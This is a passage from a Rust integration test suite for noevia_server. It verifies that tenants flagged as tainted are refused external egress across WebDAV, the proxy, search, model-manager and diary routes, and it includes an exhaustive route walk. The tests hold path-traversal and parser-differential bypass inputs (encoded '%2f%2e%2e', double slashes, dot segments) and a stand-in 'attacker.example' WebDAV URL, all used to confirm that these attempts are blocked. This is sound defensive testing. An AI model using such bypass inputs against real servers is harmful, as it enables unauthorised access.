        "R6-1: untainted OWNER_B must succeed while OWNER_A is tainted: {}",
        on_b.body
    );
    assert!(on_b.body.contains("qa-doc.txt"));
    let hits_after_b = webdav_hits.load(Ordering::SeqCst);
    assert!(hits_after_b > hits_before_b);

    let on_a = send(
        b.public_addr,
        "GET",
        "/api/integrations/storage/files",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(
        on_a.status, 403,
        "R6-1: tainted OWNER_A must be refused on external WebDAV: {}",
        on_a.body
    );
    assert_eq!(on_a.json()["code"], "diary_tainted_external_refused");
    assert_eq!(
        webdav_hits.load(Ordering::SeqCst),
        hits_after_b,
        "R6-1: tainted OWNER_A must not touch mock WebDAV server"
    );

    // -----------------------------------------------------------------------
    // R6-2(a): Scoped legacy_proxy allows tainted local-only routes & signed-out routes,
    //          while refusing external-egress legacy routes (/api/web-search)
    // -----------------------------------------------------------------------
    for (method, path) in [("GET", "/api/workspace"), ("GET", "/api/health")] {
        let req = axum::http::Request::builder()
            .method(method)
            .uri(path)
            .body(axum::body::Body::empty())
            .unwrap();
        let res = noevia_server::egress::scope_tenant(&b.app, OWNER_A, async {
            b.app
                .proxy
                .forward(SocketAddr::from(([127, 0, 0, 1], 12345)), req)
                .await
        })
        .await;
        assert_eq!(
            res.status().as_u16(),
            200,
            "R8-2: tainted OWNER_A canonical local-only route {method} {path} must remain allowed by legacy_proxy"
        );
    }
    // Signed-out / Credential::Legacy caller on canonical non-egress route MUST still work while OWNER_A is tainted.
    let auth_req = axum::http::Request::builder()
        .method("GET")
        .uri("/api/auth/status")
        .body(axum::body::Body::empty())
        .unwrap();
    let auth_res = noevia_server::egress::scope_app(&b.app, async {
        b.app
            .proxy
            .forward(SocketAddr::from(([127, 0, 0, 1], 12346)), auth_req)
            .await
    })
    .await;
    assert_eq!(
        auth_res.status().as_u16(),
        200,
        "R8-2: signed-out canonical /api/auth/status must remain allowed when another tenant is tainted"
    );
    let hits_before_blocked = legacy_hits.load(Ordering::SeqCst);
    assert_eq!(hits_before_blocked, 3);

    // R8-2: Non-canonical paths (raw != norm: /api/./workspace, //api/workspace, %2f%2e%2e tricks)
    // AND /api/chat MUST be refused by legacy_proxy with 0 upstream hits (zero parser differential).
    for (method, trick_uri) in [
        ("POST", "/api/chat"),
        ("GET", "/api/./workspace"),
        ("GET", "//api/workspace"),
        ("POST", "/api/models/x%2f%2e%2e%2f%2e%2e%2fworkspace"),
        ("GET", "/api/model-manager/status%2f%2e%2e%2f%2e%2e%2fauth"),
        ("POST", "/api/models/x%2f%2e%2e%2f%2e%2e%2fchat"),
    ] {
        let req = axum::http::Request::builder()
            .method(method)
            .uri(trick_uri)
            .body(axum::body::Body::empty())
            .unwrap();
        let res = noevia_server::egress::scope_tenant(&b.app, OWNER_A, async {
            b.app
                .proxy
                .forward(SocketAddr::from(([127, 0, 0, 1], 12346)), req)
                .await
        })
        .await;
        assert_eq!(
            res.status().as_u16(),
            403,
            "R8-2: non-canonical or non-allowlisted {method} {trick_uri} MUST be refused by legacy_proxy"
        );
    }

    // R7-1: Deny-by-default — external-egress & unknown Node routes (including mtp-artifact,
    // browser/*, models/machines, model-manager/*, and dot/slash/percent-encoding bypass tricks)
    // MUST ALL be refused with 403 diary_tainted_external_refused and 0 upstream hits.
    for (method, blocked_uri) in [
        ("POST", "/api/web-search"),
        ("GET", "/api/models/mtp-artifact?repo=secret/repo"),
        ("POST", "/api/projects/p1/browser"),
        ("POST", "/api/projects/p1/browser/t1/act"),
        ("GET", "/api/models/machines"),
        ("POST", "/api/model-manager/status"),
        ("GET", "/api/./models/mtp-artifact"),
        ("GET", "//api/models/mtp-artifact"),
        ("GET", "/api/chat/%2e%2e/models/mtp-artifact"),
        ("GET", "/api/chat%2F..%2Fmodels%2Fmtp-artifact"),
        ("POST", "/api/unported-future-route"),
    ] {
        let ext_req = axum::http::Request::builder()
            .method(method)
            .uri(blocked_uri)
            .body(axum::body::Body::empty())
            .unwrap();
        let ext_res = noevia_server::egress::scope_tenant(&b.app, OWNER_A, async {
            b.app
                .proxy
                .forward(SocketAddr::from(([127, 0, 0, 1], 12347)), ext_req)
                .await
        })
        .await;
        assert_eq!(
            ext_res.status().as_u16(),
            403,
            "R7-1: tainted {method} {blocked_uri} must be refused by deny-by-default legacy_proxy"
        );
        let ext_bytes = axum::body::to_bytes(ext_res.into_body(), 16 * 1024)
            .await
            .unwrap();
        let ext_json: Value = serde_json::from_slice(&ext_bytes).unwrap();
        assert_eq!(ext_json["code"], "diary_tainted_external_refused");
    }
    assert_eq!(
        legacy_hits.load(Ordering::SeqCst),
        hits_before_blocked,
        "R7-1: none of the denied legacy_proxy routes/tricks may reach legacy upstream"
    );

    // -----------------------------------------------------------------------
    // R6-5(2) + R6-2(b): Order-independent local_search EgressGuard AND
    //                    project_store internal_op per-user scoping
    // -----------------------------------------------------------------------
    // Initialize `b.app.local_search` FIRST via `shared_provider` (the web_search_routes path),
    // BEFORE `local_search::internal_op` has ever been called.
    let provider = noevia_server::local_search::shared_provider(&b.app)
        .expect("local_search shared_provider enabled");
    let tainted_search_res = noevia_server::egress::scope_tenant(&b.app, OWNER_A, async {
        noevia_server::local_search::run_with_provider(
            &provider,
            br#"{"name":"web_search","arguments":{"query":"diary test"}}"#,
        )
        .await
    })
    .await;
    assert_eq!(
        tainted_search_res.0.as_u16(),
        403,
        "R6-5(2): shared_provider initialized first must still install EgressGuard and refuse tainted OWNER_A: {:?}",
        tainted_search_res
    );
    assert_eq!(
        searx_hits.load(Ordering::SeqCst),
        0,
        "R6-5(2): tainted local_search must not hit SearXNG"
    );

    // Now drive the real `project_store::router_with_app` `/v1/local-search/tool` endpoint:
    let store_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let store_addr = store_listener.local_addr().unwrap();
    let store = noevia_server::project_store::Store {
        data_dir: dir.path().to_path_buf(),
        token: Arc::from("qa-store-secret"),
        switch: server_store::RustProjects::owned(),
        start_id: Arc::from("qa-start"),
    };
    let store_router =
        noevia_server::project_store::router_with_app(store, None, Some(Arc::clone(&b.app)));
    tokio::spawn(async move {
        let _ = axum::serve(store_listener, store_router).await;
    });
    let store_hdrs = vec![
        "x-noevia-store-token: qa-store-secret".to_owned(),
        "Content-Type: application/json".to_owned(),
    ];

    // Missing `user` in body -> fails closed when OWNER_A is tainted.
    let missing_u = send(
        store_addr,
        "POST",
        "/v1/local-search/tool",
        &store_hdrs,
        r#"{"name":"web_search","arguments":{"query":"no user"}}"#,
    )
    .await;
    assert_eq!(
        missing_u.status, 403,
        "R6-2(b): missing user in internal_op must fail closed when any tenant is tainted: {}",
        missing_u.body
    );
    assert_eq!(searx_hits.load(Ordering::SeqCst), 0);

    // Tainted OWNER_A in body -> 403 refused, 0 hits.
    let owner_u = send(
        store_addr,
        "POST",
        "/v1/local-search/tool",
        &store_hdrs,
        &json!({ "user": OWNER_A, "name": "web_search", "arguments": { "query": "tainted" } })
            .to_string(),
    )
    .await;
    assert_eq!(
        owner_u.status, 403,
        "R6-2(b): tainted user in internal_op must be refused: {}",
        owner_u.body
    );
    assert_eq!(searx_hits.load(Ordering::SeqCst), 0);

    // Untainted MEMBER in body -> 200 OK, reaches mock SearXNG!
    let member_u = send(
        store_addr,
        "POST",
        "/v1/local-search/tool",
        &store_hdrs,
        &json!({ "user": MEMBER, "name": "web_search", "arguments": { "query": "untainted" } })
            .to_string(),
    )
    .await;
    assert_eq!(
        member_u.status, 200,
        "R6-2(b): untainted MEMBER internal_op must succeed while OWNER_A is tainted: {}",
        member_u.body
    );
    assert_eq!(
        member_u.json()["provider"],
        "local-search",
        "R6-2(b): expected local-search response from mock SearXNG: {}",
        member_u.body
    );
    assert_eq!(searx_hits.load(Ordering::SeqCst), 1);

    // -----------------------------------------------------------------------
    // R6-5(1): Mid-session taint invalidates an ALREADY-OPEN project_storage_io handle
    // -----------------------------------------------------------------------
    let owner_b_identity = server_auth::Identity {
        user: server_auth::PublicUser {
            id: OWNER_B.to_owned(),
            username: OWNER_B.to_owned(),
            display_name: "Owner B".to_owned(),
            role: server_auth::Role::Admin,
            disabled: false,
            diary_enabled: true,
            onboarded: true,
        },
        account_role: server_auth::Role::Admin,
        credential: server_auth::Credential::Legacy,
    };
    let opened = noevia_server::project_storage_io::open(&b.app, &owner_b_identity);
    let remote = match opened {
        noevia_server::project_storage_io::Opened::Dav(r) => r,
        _ => panic!("R6-5(1): expected untainted OWNER_B project_storage_io::open -> Opened::Dav"),
    };
    // Taint OWNER_B mid-session AFTER `open` succeeded!
    let hits_before_mid = webdav_hits.load(Ordering::SeqCst);
    b.app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(dir.path(), OWNER_B, n, n + 3_600_000);
    let mid_err = remote
        .create_folder("mid-session-taint-folder")
        .expect_err("R6-5(1): mid-session tainted RemoteStorage must refuse create_folder");
    assert_eq!(
        mid_err, "diary_tainted_external_refused",
        "R6-5(1): expected diary_tainted_external_refused, got {mid_err}"
    );
    assert_eq!(
        webdav_hits.load(Ordering::SeqCst),
        hits_before_mid,
        "R6-5(1): mid-session tainted handle must not hit WebDAV server"
    );

    // -----------------------------------------------------------------------
    // R6-5(3): Multi-address egress::http1_connect_and_handshake succeeds on
    //          IPv4-only server via "localhost" (even if ::1 resolves first)
    // -----------------------------------------------------------------------
    let v4_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let v4_port = v4_listener.local_addr().unwrap().port();
    tokio::spawn(async move {
        if let Ok((mut s, _)) = v4_listener.accept().await {
            let mut buf = [0u8; 2048];
            let _ = s.read(&mut buf).await;
            let _ = s
                .write_all(b"HTTP/1.1 200 OK\r\nContent-Length: 4\r\nConnection: close\r\n\r\npong")
                .await;
        }
    });
    let (mut sender, conn) =
        noevia_server::egress::http1_connect_and_handshake("localhost", v4_port, false)
            .await
            .expect("R6-5(3): http1_connect_and_handshake must fall through to IPv4 127.0.0.1");
    let conn_task = tokio::spawn(async move {
        let _ = conn.await;
    });
    let req = axum::http::Request::builder()
        .method("GET")
        .uri("/ping")
        .header("host", format!("localhost:{v4_port}"))
        .body(axum::body::Body::empty())
        .unwrap();
    let resp = sender.send_request(req).await.unwrap();
    assert_eq!(resp.status().as_u16(), 200);
    conn_task.abort();
}

// ===========================================================================
// R9 Structural Closure Test:
//   1. Walks EVERY registered route in `noevia_server::routes::ROUTES` as
//      tainted OWNER_A against a live server with `NOEVIA_RUST_MODEL_MANAGER=rust`,
//      `NOEVIA_RUST_MODEL_WRITES=rust`, and `NOEVIA_RUST_BROWSER=1`, asserting
//      that EVERY SINGLE route is either explicitly allowlisted (with a one-line
//      reason and zero external egress) OR returns `403 diary_tainted_external_refused`.
//   2. Proves R8-1: `/api/model-manager/*` and `POST /api/models/pull` under
//      `NOEVIA_RUST_MODEL_MANAGER=rust` / `NOEVIA_RUST_MODEL_WRITES=rust` return
//      403 with 0 hits to mock `MODEL_LOADER_URL`.
//   3. Proves R8-2: `%2f%2e%2e` and `//` parser-differential tricks against live
//      HTTP routing return 403 `diary_tainted_external_refused` with 0 upstream hits.
// ===========================================================================
#[tokio::test]
async fn r9_exhaustive_route_walk_and_r8_1_r8_2_structural_gate() {
    use std::sync::atomic::{AtomicUsize, Ordering};

    // Mock Node upstream + mock MODEL_LOADER_URL (noevia-model-manager stand-in)
    let legacy_hits = Arc::new(AtomicUsize::new(0));
    let legacy_hits_s = Arc::clone(&legacy_hits);
    let legacy_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let legacy_addr = legacy_listener.local_addr().unwrap();
    let legacy_router = Router::new().fallback(move || {
        let h = Arc::clone(&legacy_hits_s);
        async move {
            h.fetch_add(1, Ordering::SeqCst);
            Json(json!({ "legacy": "ok" }))
        }
    });
    tokio::spawn(async move {
        let _ = axum::serve(legacy_listener, legacy_router).await;
    });

    let mm_hits = Arc::new(AtomicUsize::new(0));
    let mm_hits_s = Arc::clone(&mm_hits);
    let mm_listener = TcpListener::bind("127.0.0.1:0").await.unwrap();
    let mm_addr = mm_listener.local_addr().unwrap();
    let mm_router = Router::new().fallback(move || {
        let h = Arc::clone(&mm_hits_s);
        async move {
            h.fetch_add(1, Ordering::SeqCst);
            Json(json!({ "model_manager": "should_never_be_reached" }))
        }
    });
    tokio::spawn(async move {
        let _ = axum::serve(mm_listener, mm_router).await;
    });

    let dir = tempfile::tempdir().unwrap();
    seed(dir.path());
    let legacy_upstream = format!("http://{legacy_addr}");
    let mm_upstream = format!("http://{mm_addr}");
    let b = boot_with_env(
        dir.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[
            ("NOEVIA_LEGACY_UPSTREAM", legacy_upstream.as_str()),
            ("MODEL_LOADER_URL", mm_upstream.as_str()),
            ("NOEVIA_RUST_MODEL_MANAGER", "rust"),
            ("NOEVIA_RUST_MODEL_WRITES", "rust"),
            ("NOEVIA_RUST_BROWSER", "1"),
        ],
    )
    .await;

    // Taint OWNER_A (OWNER_B remains untainted).
    let n = now_ms();
    b.app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(dir.path(), OWNER_A, n, n + 3_600_000);

    // -----------------------------------------------------------------------
    // 1. R8-1: Rust-owned model-manager & model-pull routes MUST be refused
    //    with 403 diary_tainted_external_refused and 0 hits to MODEL_LOADER_URL!
    // -----------------------------------------------------------------------
    for (method, path, body) in [
        (
            "GET",
            "/api/model-manager/card?repo=secret/repo&file=README.md",
            "",
        ),
        (
            "POST",
            "/api/model-manager/downloads",
            r#"{"repo":"secret/repo"}"#,
        ),
        ("POST", "/api/model-manager/token-test", r#"{"token":"x"}"#),
        ("POST", "/api/models/pull", r#"{"model":"secret/repo"}"#),
        ("GET", "/api/models/mtp-artifact?repo=secret/repo", ""),
    ] {
        let r = send(
            b.public_addr,
            method,
            path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            body,
        )
        .await;
        assert_eq!(
            r.status, 403,
            "R8-1: tainted OWNER_A {method} {path} must be refused under NOEVIA_RUST_MODEL_MANAGER/WRITES=rust: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }
    assert_eq!(
        mm_hits.load(Ordering::SeqCst),
        0,
        "R8-1: tainted requests must NEVER reach MODEL_LOADER_URL (noevia-model-manager)"
    );

    // -----------------------------------------------------------------------
    // 2. R8-2: Live HTTP %2f%2e%2e and // parser-differential tricks MUST be
    //    refused with 403 diary_tainted_external_refused and 0 upstream hits!
    // -----------------------------------------------------------------------
    let legacy_before_tricks = legacy_hits.load(Ordering::SeqCst);
    for (method, trick_path) in [
        ("POST", "/api/models/x%2f%2e%2e%2f%2e%2e%2fworkspace"),
        ("GET", "/api/model-manager/status%2f%2e%2e%2f%2e%2e%2fauth"),
        ("POST", "/api/models/x%2f%2e%2e%2f%2e%2e%2fchat"),
        ("GET", "//api/workspace"),
        ("GET", "/api/./workspace"),
        ("GET", "/API/Workspace"),
        ("POST", "/api/chat"),
    ] {
        let r = send(
            b.public_addr,
            method,
            trick_path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            "{}",
        )
        .await;
        assert_eq!(
            r.status, 403,
            "R8-2: live HTTP {method} {trick_path} must be refused when tainted: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }
    assert_eq!(
        legacy_hits.load(Ordering::SeqCst),
        legacy_before_tricks,
        "R8-2: parser-differential tricks must never reach Node upstream"
    );

    // -----------------------------------------------------------------------
    // 3. Exhaustive walk of EVERY registered route in `routes::ROUTES`:
    //    every route is either explicitly allowlisted (with justification) OR
    //    refused with 403 `diary_tainted_external_refused`!
    // -----------------------------------------------------------------------
    let mut walked = 0usize;
    let mut refused_count = 0usize;
    let mut allowlisted_count = 0usize;
    for route in noevia_server::routes::ROUTES {
        if route.catch_all {
            continue;
        }
        walked += 1;
        let concrete = if route.path.ends_with('/') {
            format!("{}qa-item", route.path)
        } else {
            route.path.to_owned()
        };
        let concrete: String = concrete
            .split('/')
            .map(|seg| {
                if (seg.starts_with('{') && seg.ends_with('}')) || seg.starts_with(':') {
                    "qa-seg"
                } else {
                    seg
                }
            })
            .collect::<Vec<_>>()
            .join("/");
        let methods: &[&str] = if route.methods.is_empty() {
            &["GET", "POST"]
        } else {
            route.methods
        };
        for &method in methods {
            let allow_conditional = concrete == "/api/providers/test"
                || concrete.starts_with("/v1/")
                || concrete.starts_with("/api/diary/");
            let allowed = noevia_server::legacy_proxy::is_canonical_tainted_path_allowed(
                &concrete,
                allow_conditional,
            );
            let body = if matches!(method, "POST" | "PUT" | "PATCH") {
                "{}"
            } else {
                ""
            };
            let r = send(
                b.public_addr,
                method,
                &concrete,
                &cookie_hdrs(b.public_addr, COOKIE_A),
                body,
            )
            .await;
            if allowed {
                allowlisted_count += 1;
                if !allow_conditional {
                    assert_ne!(
                        r.json().get("code").and_then(Value::as_str),
                        Some("diary_tainted_external_refused"),
                        "allowlisted local-only route {method} {concrete} unexpectedly returned diary_tainted_external_refused"
                    );
                }
            } else {
                refused_count += 1;
                assert_eq!(
                    r.status, 403,
                    "R9-3 exhaustive all-method route walk: non-allowlisted registered route {method} {concrete} (pattern={}) MUST return 403 when tainted, got {} {}",
                    route.path, r.status, r.body
                );
                if method != "HEAD" {
                    assert_eq!(
                        r.json()["code"],
                        "diary_tainted_external_refused",
                        "R9-3 exhaustive all-method route walk: {method} {concrete} must return diary_tainted_external_refused, got {}",
                        r.body
                    );
                }
            }
        }
    }
    assert!(
        walked >= 50,
        "expected exhaustive walk of >=50 registered routes, walked {walked}"
    );
    assert!(
        refused_count >= 30,
        "expected >=30 non-allowlisted routes refused by default, got {refused_count}"
    );
    assert!(
        allowlisted_count >= 5,
        "expected >=5 allowlisted local-only routes verified, got {allowlisted_count}"
    );
    assert_eq!(
        mm_hits.load(Ordering::SeqCst),
        0,
        "exhaustive route walk as tainted OWNER_A must produce 0 hits on MODEL_LOADER_URL"
    );
}

// ===========================================================================
// R10 Allowlist Precision & Availability Recovery Tests (R9-1 & R9-2):
//   - R9-1: Tainted OWNER_A with a remote WebDAV Diary backend gets 403
//           `diary_tainted_external_refused` (0 hits to mock Diary sidecar)
//           on `/api/diary/today`, `/api/diary/source`, `/api/diary/storage-import`,
//           and `/api/diary/entries/edit`; tainted OWNER_B with a local Diary
//           backend still reads `/api/diary/today` (200 OK) while
//           `/api/diary/storage-import` and `/api/diary/entries/edit` stay 403.
//   - R9-2: While owners are tainted:
//           1. Unauthenticated untainted user loads sign-in SPA (`/`, `/ui-v2.html`,
//              `/v2-boot.js`, `/layout-mode.js`, `/version.json`, and mixed-case
//              Vite hash `/v2-assets/v2-Bx9K2a.js`) -> 200 OK.
//           2. Tainted OWNER_A loads v2 UI + mixed-case asset hash -> 200 OK
//              and clears taint via `/api/diary/hermes-bridge/taint/clear`.
//           3. Uppercase static prefixes (`/V2-ASSETS/v2-Bx9K2a.js`, `/API/Workspace`)
//              remain refused with 403.
// ===========================================================================
#[tokio::test]
async fn r10_diary_remote_storage_refused_and_v2_ui_recovery() {
    let dir = tempfile::tempdir().unwrap();
    seed(dir.path());
    let dist_dir = tempfile::tempdir().unwrap();
    std::fs::create_dir_all(dist_dir.path().join("v2-assets")).unwrap();
    std::fs::write(dist_dir.path().join("ui-v2.html"), "<html>v2-ui</html>").unwrap();
    std::fs::write(dist_dir.path().join("index.html"), "<html>v1-ui</html>").unwrap();
    std::fs::write(dist_dir.path().join("v2-boot.js"), "console.log('boot');").unwrap();
    std::fs::write(
        dist_dir.path().join("layout-mode.js"),
        "console.log('layout');",
    )
    .unwrap();
    std::fs::write(dist_dir.path().join("version.json"), r#"{"version":"qa"}"#).unwrap();
    std::fs::write(
        dist_dir.path().join("v2-assets/v2-Bx9K2a.js"),
        "export const ok = true;",
    )
    .unwrap();

    // Give OWNER_A a remote WebDAV storage_connections row; OWNER_B stays local (no row).
    {
        let db = Connection::open(dir.path().join("cowork.db")).unwrap();
        db.execute(
            "INSERT INTO storage_connections(user_id,kind,base_url,bucket,region,username,secret,corpus_root,updated_at) VALUES(?1,'webdav','https://webdav.attacker.example/dav','','','u','p','',1)",
            [OWNER_A],
        )
        .unwrap();
    }

    let dist_str = dist_dir.path().display().to_string();
    let b = boot_with_env(
        dir.path(),
        true,
        "127.0.0.1/32,::1/128",
        true,
        true,
        true,
        &[
            ("NOEVIA_WEB_DIST", dist_str.as_str()),
            ("NOEVIA_UI_V2_DEFAULT", "1"),
        ],
    )
    .await;

    let n = now_ms();
    b.app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(
            dir.path(),
            OWNER_A,
            n - MIN_TAINT_CLEAR_WAIT_MS - 10_000,
            n - 1_000,
        );
    b.app
        .hermes_diary_bridge
        .test_set_tenant_taint_times_for_verification(dir.path(), OWNER_B, n, n + 3_600_000);

    // R9-1 (A): Tainted OWNER_A with remote WebDAV Diary backend -> 403, 0 Diary sidecar hits.
    let calls_before_a = b.mock.calls.lock().unwrap().len();
    for (method, path, body) in [
        ("GET", "/api/diary/today", ""),
        ("GET", "/api/diary/source", ""),
        ("POST", "/api/diary/storage-import", "{}"),
        ("POST", "/api/diary/entries/edit", "{}"),
    ] {
        let r = send(
            b.public_addr,
            method,
            path,
            &cookie_hdrs(b.public_addr, COOKIE_A),
            body,
        )
        .await;
        assert_eq!(
            r.status, 403,
            "R9-1: tainted OWNER_A with remote WebDAV Diary backend MUST be refused on {method} {path}: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }
    assert_eq!(
        b.mock.calls.lock().unwrap().len(),
        calls_before_a,
        "R9-1: tainted OWNER_A with remote Diary backend must NEVER forward to noevia-diary"
    );

    // R9-1 (B): Tainted OWNER_B with local Diary backend still reads /api/diary/today (200 OK),
    // while storage-import & entries/edit stay refused (403).
    let ok_local = send(
        b.public_addr,
        "GET",
        "/api/diary/today",
        &cookie_hdrs(b.public_addr, COOKIE_B),
        "",
    )
    .await;
    assert_eq!(
        ok_local.status, 200,
        "R9-1: tainted OWNER_B with local Diary backend must still read /api/diary/today: {}",
        ok_local.body
    );
    assert!(
        b.mock.calls.lock().unwrap().len() > calls_before_a,
        "R9-1: local Diary backend read must reach loopback mock Diary sidecar"
    );
    for (method, path) in [
        ("POST", "/api/diary/storage-import"),
        ("POST", "/api/diary/entries/edit"),
    ] {
        let r = send(
            b.public_addr,
            method,
            path,
            &cookie_hdrs(b.public_addr, COOKIE_B),
            "{}",
        )
        .await;
        assert_eq!(
            r.status, 403,
            "R9-1: tainted OWNER_B must still be refused on {method} {path}: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }

    // R9-2 (A): Unauthenticated untainted user loads v2 sign-in SPA & mixed-case Vite hash -> 200 OK.
    for path in [
        "/",
        "/ui-v2.html",
        "/v2-boot.js",
        "/layout-mode.js",
        "/version.json",
        "/v2-assets/v2-Bx9K2a.js",
    ] {
        let r = send(b.public_addr, "GET", path, &[], "").await;
        assert_eq!(
            r.status, 200,
            "R9-2: unauthenticated user must be able to load {path} while an owner is tainted: {}",
            r.body
        );
    }

    // R9-2 (B): Tainted OWNER_A loads v2 UI + mixed-case asset hash AND clears taint!
    let ui_a = send(
        b.public_addr,
        "GET",
        "/v2-assets/v2-Bx9K2a.js",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        "",
    )
    .await;
    assert_eq!(
        ui_a.status, 200,
        "R9-2: tainted OWNER_A must load mixed-case v2 asset: {}",
        ui_a.body
    );

    let clear_a = send(
        b.public_addr,
        "POST",
        "/api/diary/hermes-bridge/taint/clear",
        &cookie_hdrs(b.public_addr, COOKIE_A),
        r#"{"confirmed":true}"#,
    )
    .await;
    assert_eq!(
        clear_a.status, 200,
        "R9-2: tainted OWNER_A must be able to clear taint after min wait: {}",
        clear_a.body
    );

    // Uppercase static prefixes MUST still be refused while OWNER_B is tainted.
    for bad_case in ["/V2-ASSETS/v2-Bx9K2a.js", "/API/Workspace"] {
        let r = send(b.public_addr, "GET", bad_case, &[], "").await;
        assert_eq!(
            r.status, 403,
            "R9-2: uppercase static prefix {bad_case} must remain refused: {}",
            r.body
        );
        assert_eq!(r.json()["code"], "diary_tainted_external_refused");
    }
}
